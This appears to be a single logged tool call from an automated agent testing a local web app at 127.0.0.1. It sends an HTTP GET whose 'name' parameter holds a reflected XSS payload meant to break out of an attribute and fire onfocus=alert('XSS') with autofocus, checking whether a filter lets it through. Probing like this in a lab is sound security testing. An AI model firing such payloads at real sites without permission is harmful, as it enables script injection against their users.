# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, observe if double quote breaks out of value attribute and onfocus/autofocus survive filtering","directly_call_identifier":"test_input_onfocus_quote_break","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\" onfocus=alert('XSS') autofocus x=\"","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32834/page"}}
```

